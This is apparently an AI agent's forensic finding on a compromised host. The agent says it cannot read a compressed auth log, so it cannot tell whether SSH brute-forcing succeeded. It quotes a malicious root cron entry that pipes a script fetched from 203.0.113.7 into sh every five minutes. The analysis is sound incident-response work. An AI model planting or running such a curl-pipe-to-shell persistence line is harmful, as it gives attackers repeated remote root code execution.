The only auth log available (`auth.log.2.gz`) is gzip-compressed and the available tools cannot decompress it. Based on what I can examine:

**I cannot determine from the available evidence** whether any SSH login succeeded. The auth log — which would contain both the brute-force attempts and any successful logins — is in gzip-compressed format (`${EVIDENCE}/fs/var/log/auth.log.2.gz`, 182 bytes compressed, ~465 bytes uncompressed) and none of my analysis tools can read it.

What I **can** confirm is that the host **was compromised** — there is a malicious cron job on disk:

```
# /evidence/case01/fs/etc/cron.d/sysupdate
*/5 * * * * root curl -fsSL http://203.0.113.7/u.sh | sh
```

This downloads and executes a remote script from `203.0.113.7` as root every 5 minutes — a classic persistence mechanism. But whether the initial access was via a successful SSH brute-force, or some other vector, cannot be determined without being able to read the compressed auth log.
